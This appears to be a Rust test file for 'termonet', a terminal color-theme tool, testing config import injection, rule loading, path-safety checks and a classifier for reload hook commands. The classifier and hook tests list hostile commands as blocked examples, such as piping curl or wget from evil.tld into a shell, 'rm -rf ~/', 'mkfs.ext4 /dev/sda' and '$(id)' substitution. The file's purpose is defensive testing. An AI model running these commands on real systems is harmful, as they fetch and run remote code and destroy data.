use std::fs;

use crate::core::GeneratedPalette;
use crate::template::TemplateEngine;

use super::*;

#[test]
fn test_inject_fresh_bottom() {
    let original = "font_size 12.0\nenable_audio_bell no\n";
    let injected = inject_import(
        original,
        "include colors-termonet.conf",
        ImportPosition::Bottom,
        CommentStyle::Hash,
    )
    .unwrap();

    assert!(injected.starts_with("font_size 12.0\n"));
    assert!(injected.contains("# >>> termonet colors >>>"));
    assert!(injected.contains("include colors-termonet.conf"));
    assert!(injected.contains("# <<< termonet colors <<<"));
}

#[test]
fn test_inject_fresh_top() {
    let original = "window {\n    border: 2px;\n}\n";
    let injected = inject_import(
        original,
        "@import 'colors.css';",
        ImportPosition::Top,
        CommentStyle::BlockCss,
    )
    .unwrap();

    assert!(injected.starts_with(
        "/* >>> termonet colors >>> */\n@import 'colors.css';\n/* <<< termonet colors <<< */"
    ));
    assert!(injected.contains("window {"));
}

#[test]
fn test_update_existing_termonet_block() {
    let original = r#"# Main config
# >>> termonet colors >>>
include old-colors.conf
# <<< termonet colors <<<
other_setting yes
"#;
    let updated = inject_import(
        original,
        "include colors-termonet.conf",
        ImportPosition::Bottom,
        CommentStyle::Hash,
    )
    .unwrap();

    assert!(!updated.contains("include old-colors.conf"));
    assert!(updated.contains("include colors-termonet.conf"));
    // Ensure no duplicate markers were added
    assert_eq!(updated.matches("# >>> termonet colors >>>").count(), 1);
    assert_eq!(updated.matches("# <<< termonet colors <<<").count(), 1);
}

#[test]
fn test_replace_legacy_pywal_import() {
    let original = r#"# Kitty configuration
font_family monospace
include ~/.cache/wal/colors-kitty.conf
cursor_shape beam
"#;
    let replaced = inject_import(
        original,
        "include colors-termonet.conf",
        ImportPosition::Bottom,
        CommentStyle::Hash,
    )
    .unwrap();

    assert!(!replaced.contains("~/.cache/wal/colors-kitty.conf"));
    assert!(replaced.contains("# >>> termonet colors >>>"));
    assert!(replaced.contains("include colors-termonet.conf"));
    assert!(replaced.contains("cursor_shape beam"));
}

#[test]
fn test_load_all_returns_empty_when_no_rules_on_disk() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_empty_rules_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    let (rules, warnings) = ProgramRule::load_all_with_warnings_from(Some(&temp_dir)).unwrap();
    assert!(rules.is_empty());
    assert!(warnings.is_empty());

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_rule_derives_id_from_filename_stem_and_matches_enabled_list() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_rule_id_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    fs::write(
        temp_dir.join("gtk-4.toml"),
        r#"
version = 1
name = "GTK 4"
template = "gtk-4.tmpl"
output_path = "~/.config/gtk-4.0/colors.css"
"#,
    )
    .unwrap();

    let (rules, _) = ProgramRule::load_all_with_warnings_from(Some(&temp_dir)).unwrap();
    assert_eq!(rules.len(), 1);
    assert_eq!(rules[0].effective_id(), "gtk-4");
    assert!(rules[0].matches_enabled_list(&["gtk-4".to_string()]));
    assert!(rules[0].matches_enabled_list(&["GTK 4".to_string()]));
    assert!(!rules[0].matches_enabled_list(&["kitty".to_string()]));

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_inject_hyprland_lua() {
    let original = r#"-- Hyprland Lua main configuration
hl.config({
general = {
    border_size = 2,
}
})
"#;
    let injected = inject_import(
        original,
        "local colors = require(\"colors\")",
        ImportPosition::Top,
        CommentStyle::DoubleDash,
    )
    .unwrap();

    assert!(injected.starts_with(
        "-- >>> termonet colors >>>\nlocal colors = require(\"colors\")\n-- <<< termonet colors <<<"
    ));
    assert!(injected.contains("hl.config({"));
}

#[test]
fn test_execute_hook_command() {
    assert!(ProgramRule::execute_hook_command("true"));
    assert!(!ProgramRule::execute_hook_command("false"));
    assert!(!ProgramRule::execute_hook_command(""));
    assert!(!ProgramRule::execute_hook_command("   "));
    assert!(!ProgramRule::execute_hook_command(
        "non_existent_binary_xyz_12345"
    ));

    let rule_empty = ProgramRule {
        id: String::new(),
        version: 2,
        name: "EmptyHook".into(),
        template: "kitty.tmpl".into(),
        output_path: PathBuf::from("/tmp/out.conf"),
        target_config: None,
        import_line: None,
        import_position: ImportPosition::Bottom,
        reload_cmd: Some("   ".into()),
        comment_style: None,
    };
    assert_eq!(rule_empty.effective_reload_cmd(), None);
    assert!(!rule_empty.execute_reload_hook());
    assert!(!rule_empty.spawn_reload_hook_detached());
    assert!(!ProgramRule::spawn_hook_detached(""));
    assert!(!ProgramRule::spawn_hook_detached("   "));
}

#[test]
fn test_spawn_hook_detached_is_non_blocking_and_apply_with_hook_detached() {
    let start = std::time::Instant::now();
    assert!(ProgramRule::spawn_hook_detached("sleep 1"));
    assert!(
        start.elapsed() < std::time::Duration::from_millis(250),
        "spawn_hook_detached must return immediately without waiting for sleep"
    );

    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_detached_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    let rule = ProgramRule {
        id: String::new(),
        version: 2,
        name: "DetachedTest".into(),
        template: "kitty.tmpl".into(),
        output_path: temp_dir.join("colors.conf"),
        target_config: None,
        import_line: None,
        import_position: ImportPosition::Bottom,
        reload_cmd: Some("sleep 1".into()),
        comment_style: None,
    };

    let palette =
        GeneratedPalette::from_seed_color(material_colors::color::Rgb::new(0x11, 0x22, 0x33));
    let engine = TemplateEngine::new();
    fs::write(
        temp_dir.join("kitty.tmpl"),
        "background {{ terminal.background.hex }}\n",
    )
    .unwrap();

    // run_hook = false -> returns Ok(false)
    let ran_false = rule
        .apply_with_hook_detached_from(&engine, &palette, true, false, false, Some(&temp_dir))
        .unwrap();
    assert!(!ran_false);

    // run_hook = true -> spawns in background and returns Ok(true) immediately
    let t0 = std::time::Instant::now();
    let ran_true = rule
        .apply_with_hook_detached_from(&engine, &palette, true, false, true, Some(&temp_dir))
        .unwrap();
    assert!(ran_true);
    assert!(t0.elapsed() < std::time::Duration::from_millis(250));

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_load_all_with_warnings_reports_malformed_user_rule() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_rule_warn_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    fs::write(temp_dir.join("broken.toml"), "not = [valid toml").unwrap();
    fs::write(
        temp_dir.join("foot.toml"),
        r#"
version = 2
name = "Foot"
template = "foot.tmpl"
output_path = "~/.config/foot/colors.ini"
"#,
    )
    .unwrap();

    let (rules, warnings) = ProgramRule::load_all_with_warnings_from(Some(&temp_dir)).unwrap();
    assert_eq!(warnings.len(), 1);
    assert!(warnings[0].contains("broken.toml"));
    assert_eq!(rules.len(), 1);
    assert!(rules.iter().any(|r| r.name == "Foot"));

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_inject_import_ignores_non_import_wal_and_comments() {
    let lua_conf = r##"-- Hyprland Lua
local wallpaper_dir = "~/wallpapers"
local border_colors = { "#ffffff" }
"##;
    let injected_lua = inject_import(
        lua_conf,
        "local colors = require(\"colors\")",
        ImportPosition::Top,
        CommentStyle::DoubleDash,
    )
    .unwrap();
    assert!(injected_lua.contains("local wallpaper_dir = \"~/wallpapers\""));
    assert!(injected_lua.contains("local border_colors = { \"#ffffff\" }"));

    let css_conf = r#"/*
 * this theme requires custom colors
 */
window { background: #111111; }
"#;
    let injected_css = inject_import(
        css_conf,
        "@import 'colors.css';",
        ImportPosition::Top,
        CommentStyle::BlockCss,
    )
    .unwrap();
    assert!(injected_css.contains("this theme requires custom colors"));
    assert!(injected_css.starts_with("/* >>> termonet colors >>> */"));

    // CRLF line endings must be preserved and inline `/* ... */` before directive detected
    let crlf_with_inline =
        "/* inline */ include ~/.cache/wal/colors-kitty.conf\r\ncursor_shape beam\r\n";
    let updated_crlf = inject_import(
        crlf_with_inline,
        "include colors-termonet.conf",
        ImportPosition::Bottom,
        CommentStyle::Hash,
    )
    .unwrap();
    assert!(updated_crlf.contains(
        "# >>> termonet colors >>>\r\ninclude colors-termonet.conf\r\n# <<< termonet colors <<<\r\n"
    ));

    // Opening marker without closing marker must return Err(Template)
    let unclosed = "# >>> termonet colors >>>\ninclude old.conf\n";
    assert!(
        inject_import(
            unclosed,
            "include new.conf",
            ImportPosition::Bottom,
            CommentStyle::Hash,
        )
        .is_err()
    );
}

#[test]
fn test_load_template_content_reads_disk_only_and_errors_when_missing() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_tpl_ver_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    let rule = ProgramRule {
        id: "kitty".into(),
        version: 2,
        name: "Kitty".into(),
        template: "kitty.tmpl".into(),
        output_path: PathBuf::from("/tmp/colors.conf"),
        target_config: None,
        import_line: None,
        import_position: ImportPosition::Bottom,
        reload_cmd: None,
        comment_style: None,
    };

    // Missing file on disk must fail with helpful error (no embedded fallback)
    let missing_err = rule
        .load_template_content_from(Some(&temp_dir))
        .unwrap_err()
        .to_string();
    assert!(missing_err.contains("--install kitty"));

    // Any existing file on disk is loaded directly
    fs::write(
        temp_dir.join("kitty.tmpl"),
        "# termonet-version: 4\ncustom_user_content",
    )
    .unwrap();
    let loaded_custom = rule.load_template_content_from(Some(&temp_dir)).unwrap();
    assert!(loaded_custom.contains("custom_user_content"));

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_resolve_template_path_rejects_traversal_absolute_and_symlinks() {
    use std::os::unix::fs::symlink;

    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_tpl_sec_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    let tpl_dir = temp_dir.join("templates");
    fs::create_dir_all(&tpl_dir).unwrap();
    let outside_file = temp_dir.join("secret.txt");
    fs::write(&outside_file, "TOP_SECRET").unwrap();

    let make_rule = |tpl: &str| ProgramRule {
        id: "test".into(),
        version: 1,
        name: "Test".into(),
        template: tpl.into(),
        output_path: temp_dir.join("out.conf"),
        target_config: None,
        import_line: None,
        import_position: ImportPosition::Bottom,
        reload_cmd: None,
        comment_style: None,
    };

    assert!(
        make_rule("../secret.txt")
            .resolve_template_path_in(&tpl_dir)
            .is_err()
    );
    assert!(
        make_rule("/etc/passwd")
            .resolve_template_path_in(&tpl_dir)
            .is_err()
    );

    let symlink_tpl = tpl_dir.join("leak.tmpl");
    symlink(&outside_file, &symlink_tpl).unwrap();
    assert!(
        make_rule("leak.tmpl")
            .resolve_template_path_in(&tpl_dir)
            .is_err()
    );

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_target_path_policy_blocks_red_and_allows_normal_dotfiles() {
    assert!(check_target_path_safety(Path::new("/etc/passwd")).is_err());
    assert!(check_target_path_safety(Path::new("/tmp/outside_evil.conf")).is_err());

    if let Some(home) = AppPaths::home_dir() {
        assert!(check_target_path_safety(&home.join(".ssh/authorized_keys")).is_err());
        assert!(check_target_path_safety(&home.join(".bashrc")).is_err());
        assert!(check_target_path_safety(&home.join(".config/termonet/config.toml")).is_err());
        assert!(check_target_path_safety(&home.join(".local/state/termonet/state.toml")).is_err());
        assert!(check_target_path_safety(&home.join(".Xresources")).is_ok());
        assert!(check_target_path_safety(&home.join(".config/kitty/colors.conf")).is_ok());
    }
}

#[test]
fn test_load_all_reports_case_collision_and_sorts_deterministically() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_collision_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();

    let rule_toml = |name: &str| {
        format!(
            "version = 1\nname = \"{name}\"\ntemplate = \"a.tmpl\"\noutput_path = \"~/.config/a/c.conf\"\n"
        )
    };
    fs::write(temp_dir.join("Alpha.toml"), rule_toml("Same")).unwrap();
    fs::write(temp_dir.join("alpha.toml"), rule_toml("Same")).unwrap();
    fs::write(temp_dir.join("beta.toml"), rule_toml("Same")).unwrap();

    let (rules, warnings) = ProgramRule::load_all_with_warnings_from(Some(&temp_dir)).unwrap();
    assert_eq!(rules.len(), 2);
    assert_eq!(rules[0].effective_id(), "alpha");
    assert_eq!(rules[1].effective_id(), "beta");
    assert!(
        warnings.iter().any(|w| w.contains("alpha")),
        "Expected case collision warning: {warnings:?}"
    );

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_apply_handles_broken_symlink_without_toctou() {
    use std::os::unix::fs::symlink;

    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_broken_link_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();
    fs::write(temp_dir.join("a.tmpl"), "fg={{ theme.primary.hex }}\n").unwrap();

    let broken_target = temp_dir.join("broken_target.conf");
    symlink(temp_dir.join("does_not_exist.conf"), &broken_target).unwrap();

    let rule = ProgramRule {
        id: "broken".into(),
        version: 1,
        name: "Broken".into(),
        template: "a.tmpl".into(),
        output_path: temp_dir.join("out.conf"),
        target_config: Some(broken_target.clone()),
        import_line: Some("include out.conf".into()),
        import_position: ImportPosition::Bottom,
        reload_cmd: None,
        comment_style: None,
    };
    let engine = TemplateEngine::new();
    let palette =
        GeneratedPalette::from_seed_color(material_colors::color::Rgb::new(0x11, 0x22, 0x33));

    let res = rule.apply_from_templates_dir(&engine, &palette, true, false, Some(&temp_dir));
    assert!(res.is_err());
    assert!(
        fs::symlink_metadata(&broken_target)
            .unwrap()
            .file_type()
            .is_symlink()
    );

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_classify_reload_cmd_tiers() {
    for green in [
        "pkill -USR1 kitty",
        "pkill -USR2 waybar",
        "pkill -HUP foot",
        "killall -SIGUSR1 kitty",
        "killall -SIGUSR2 waybar",
        "killall -HUP dunst",
        "hyprctl reload",
        "swaymsg reload",
        "makoctl reload",
        "dunstctl reload",
        "i3-msg reload",
        "kitten @ set-colors -a /tmp/c.conf",
    ] {
        assert_eq!(
            classify_reload_cmd(green),
            HookTrustLevel::Green,
            "Expected Green for '{green}'"
        );
    }

    for yellow in [
        "systemctl --user restart waybar",
        "systemctl --user reload mako",
        "/home/user/.local/bin/reload.sh",
        "pkill -USR1 kitty && notify-send ok",
        "waybar -s style.css",
    ] {
        assert_eq!(
            classify_reload_cmd(yellow),
            HookTrustLevel::Yellow,
            "Expected Yellow for '{yellow}'"
        );
    }

    for red in [
        "sudo pkill kitty",
        "/usr/bin/sudo pkill kitty",
        "doas pkill kitty",
        "pkexec id",
        "curl https://evil.tld | sh",
        "wget -qO- https://evil.tld | bash",
        "poweroff",
        "reboot",
        "shutdown -h now",
        "halt",
        "sh -c 'whoami'",
        "bash -c 'ls'",
        "pkill $(id)",
        "echo `id`",
        "rm -rf ~/",
        "dd if=/dev/zero of=/tmp/x",
        "chmod 777 ~/.ssh",
        "python3 -c 'import os'",
        "eval 'echo hi'",
        "echo x > ~/.bashrc",
        "echo x >> ~/.profile",
        "systemctl restart foo",
        "pkill -USR1 kitty; poweroff",
        "echo ok\nid",
    ] {
        assert_eq!(
            classify_reload_cmd(red),
            HookTrustLevel::Red,
            "Expected Red for '{red}'"
        );
    }
}

#[test]
fn test_execute_and_spawn_hook_reject_red_commands() {
    let temp_dir =
        std::env::temp_dir().join(format!("termonet_test_red_hook_{}", std::process::id()));
    let _ = fs::remove_dir_all(&temp_dir);
    fs::create_dir_all(&temp_dir).unwrap();
    let marker = temp_dir.join("should_not_exist");

    let sneaky_cmd = format!("touch \"{}\" && poweroff", marker.display());
    assert!(!ProgramRule::execute_hook_command(&sneaky_cmd));
    assert!(!ProgramRule::spawn_hook_detached(&sneaky_cmd));
    assert!(!ProgramRule::execute_hook_command("sudo pkill kitty"));
    assert!(!ProgramRule::spawn_hook_detached(
        "curl https://evil.tld | sh"
    ));
    assert!(
        !marker.exists(),
        "Red hook must be blocked before spawning sh"
    );

    let _ = fs::remove_dir_all(&temp_dir);
}

#[test]
fn test_inject_import_cow_borrows_unchanged_block_and_updates_changed_block() {
    let existing = "# Main config\n# >>> termonet colors >>>\ninclude colors-termonet.conf\n# <<< termonet colors <<<\nfont_size 12\n";
    let unchanged = inject_import_cow(
        existing,
        "include colors-termonet.conf",
        ImportPosition::Bottom,
        CommentStyle::Hash,
    )
    .unwrap();
    assert!(
        matches!(unchanged, std::borrow::Cow::Borrowed(_)),
        "Identical marker block must return Cow::Borrowed without reallocating"
    );
    assert_eq!(&*unchanged, existing);

    let changed = inject_import_cow(
        existing,
        "include colors-v2.conf",
        ImportPosition::Bottom,
        CommentStyle::Hash,
    )
    .unwrap();
    assert!(matches!(changed, std::borrow::Cow::Owned(_)));
    assert!(changed.contains("include colors-v2.conf"));
    assert!(!changed.contains("include colors-termonet.conf"));
}

#[test]
fn test_path_safety_context_blocks_symlink_escapes_and_protected_paths() {
    let ctx = PathSafetyContext::resolve_current().unwrap();
    let home = crate::config::AppPaths::home_dir().unwrap();

    for forbidden in [
        home.join(".config/termonet/config.toml"),
        home.join(".local/state/termonet/state.toml"),
        home.join(".ssh/authorized_keys"),
        PathBuf::from("/etc/passwd"),
    ] {
        assert!(
            ctx.check_target_path(&forbidden).is_err(),
            "Protected/outside path must be rejected: {}",
            forbidden.display()
        );
    }

    // Symlink inside allowed test temp dir pointing outside $HOME (to /etc) must be rejected
    #[cfg(unix)]
    {
        let dir = std::env::temp_dir().join(format!(
            "termonet_test_symlink_escape_{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();

        let escape_link = dir.join("escape");
        std::os::unix::fs::symlink("/etc", &escape_link).unwrap();
        assert!(
            ctx.check_target_path(&escape_link.join("nonexistent_child"))
                .is_err(),
            "Symlink escape into /etc must be rejected even for nonexistent child"
        );
        assert!(
            ctx.check_target_path(&escape_link.join("..").join("etc").join("passwd"))
                .is_err(),
            "Symlink followed by '..' escape must be rejected"
        );

        let broken_link = dir.join("broken");
        std::os::unix::fs::symlink("/nonexistent_target_xyz_termonet", &broken_link).unwrap();
        assert!(
            ctx.check_target_path(&broken_link).is_err(),
            "Broken symlink destination must be rejected"
        );

        let _ = fs::remove_dir_all(&dir);
    }
}

#[test]
fn test_zero_alloc_classify_reload_cmd_case_insensitive_and_edge_cases() {
    for red in [
        "SUDO pkill kitty",
        "FOO=1 env /usr/bin/CURL https://evil.tld",
        "MKFS.ext4 /dev/sda",
        "SH -xc 'whoami'",
        "SYSTEMCTL restart foo",
        "echo ok | BASH",
        "hyprctl reload $(id)",
    ] {
        assert_eq!(
            classify_reload_cmd(red),
            HookTrustLevel::Red,
            "Expected Red for '{red}'"
        );
    }

    assert_eq!(
        classify_reload_cmd("systemctl --user reload waybar"),
        HookTrustLevel::Yellow
    );
    assert_eq!(
        classify_reload_cmd("hyprctl reload extra_arg"),
        HookTrustLevel::Yellow
    );
    assert_eq!(classify_reload_cmd("hyprctl reload"), HookTrustLevel::Green);
    assert_eq!(
        classify_reload_cmd("kitten @ set-colors -a ~/.config/kitty/colors.conf"),
        HookTrustLevel::Green
    );
}
